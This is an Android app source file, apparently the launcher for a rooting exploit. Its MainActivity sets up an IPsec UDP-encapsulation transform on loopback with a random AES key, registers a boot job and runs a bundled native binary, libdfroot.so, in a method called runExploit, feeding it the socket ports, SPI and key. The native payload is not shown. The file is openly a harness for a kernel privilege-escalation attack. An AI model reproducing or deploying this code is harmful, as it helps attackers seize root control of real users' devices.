package df.rootmin;

import android.app.Activity;
import android.content.Context;
import android.net.IpSecAlgorithm;
import android.net.IpSecManager;
import android.net.IpSecTransform;
import android.os.Build;
import android.os.Bundle;
import android.util.Log;
import android.view.WindowManager;
import android.widget.TextView;

import java.io.BufferedReader;
import java.io.File;
import java.io.InputStreamReader;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.security.SecureRandom;
import java.util.ArrayList;
import java.util.List;
import java.util.concurrent.TimeUnit;

public class MainActivity extends Activity {
    private static final String TAG = "dfrootmin";
    private static boolean sStarted;
    private TextView output;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        output = new TextView(this);
        output.setTextSize(12);
        output.setPadding(32, 32, 32, 32);
        setContentView(output);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
        BootReceiver.scheduleJob(this);
        if (!sStarted) {
            sStarted = true;
            new Thread(() -> {
                if (!BootReceiver.acquire()) {
                    report("recovery already running");
                    return;
                }
                try {
                    runExploit();
                } finally {
                    BootReceiver.release();
                }
            }, "dfroot-run").start();
        }
    }

    private void report(String msg) {
        Log.i(TAG, msg);
        runOnUiThread(() -> output.append(msg + "\n"));
    }

    private static String hex(byte[] b) {
        StringBuilder sb = new StringBuilder(b.length * 2);
        for (byte x : b) sb.append(String.format("%02x", x));
        return sb.toString();
    }

    private void runExploit() {
        IpSecManager.UdpEncapsulationSocket encapSock = null;
        IpSecManager.SecurityParameterIndex spi = null;
        IpSecTransform transform = null;
        try {
            report("device: " + Build.MODEL + " android " + Build.VERSION.RELEASE
                    + " kernel " + System.getProperty("os.version"));

            File bin = new File(getApplicationInfo().nativeLibraryDir, "libdfroot.so");
            report("native: " + bin + " exists=" + bin.exists());
            if (!bin.exists()) {
                report("native binary missing");
                return;
            }

            IpSecManager ipsec = (IpSecManager) getSystemService(Context.IPSEC_SERVICE);
            if (ipsec == null) {
                report("IpSecManager unavailable");
                return;
            }

            encapSock = ipsec.openUdpEncapsulationSocket();
            InetAddress loopback = InetAddress.getByName("127.0.0.1");
            spi = ipsec.allocateSecurityParameterIndex(loopback);

            byte[] aesKey = new byte[32];
            new SecureRandom().nextBytes(aesKey);

            DatagramSocket senderSock = new DatagramSocket();
            int senderPort = senderSock.getLocalPort();
            senderSock.close();

            transform = new IpSecTransform.Builder(this)
                    .setEncryption(new IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, aesKey))
                    .setIpv4Encapsulation(encapSock, senderPort)
                    .buildTransportModeTransform(loopback, spi);
            report("ipsec ready encap=" + encapSock.getPort()
                    + " sender=" + senderPort + " spi=" + Integer.toUnsignedString(spi.getSpi()));

            List<String> cmd = new ArrayList<>();
            cmd.add(bin.getAbsolutePath());
            cmd.add("--encap-port"); cmd.add(String.valueOf(encapSock.getPort()));
            cmd.add("--sender-port"); cmd.add(String.valueOf(senderPort));
            cmd.add("--spi"); cmd.add(Integer.toUnsignedString(spi.getSpi()));
            cmd.add("--aes-key"); cmd.add(hex(aesKey));

            Process p = new ProcessBuilder(cmd).redirectErrorStream(true).start();
            BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
            for (String line; (line = r.readLine()) != null; ) {
                report(line);
            }
            boolean finished = p.waitFor(600, TimeUnit.SECONDS);
            if (!finished) {
                p.destroy();
                report("native timeout");
            } else {
                report("native exit=" + p.exitValue());
            }
        } catch (Throwable t) {
            report("exception: " + t);
            Log.e(TAG, "exploit exception", t);
        } finally {
            try { if (transform != null) transform.close(); } catch (Throwable ignored) {}
            try { if (spi != null) spi.close(); } catch (Throwable ignored) {}
            try { if (encapSock != null) encapSock.close(); } catch (Throwable ignored) {}
        }
    }
}
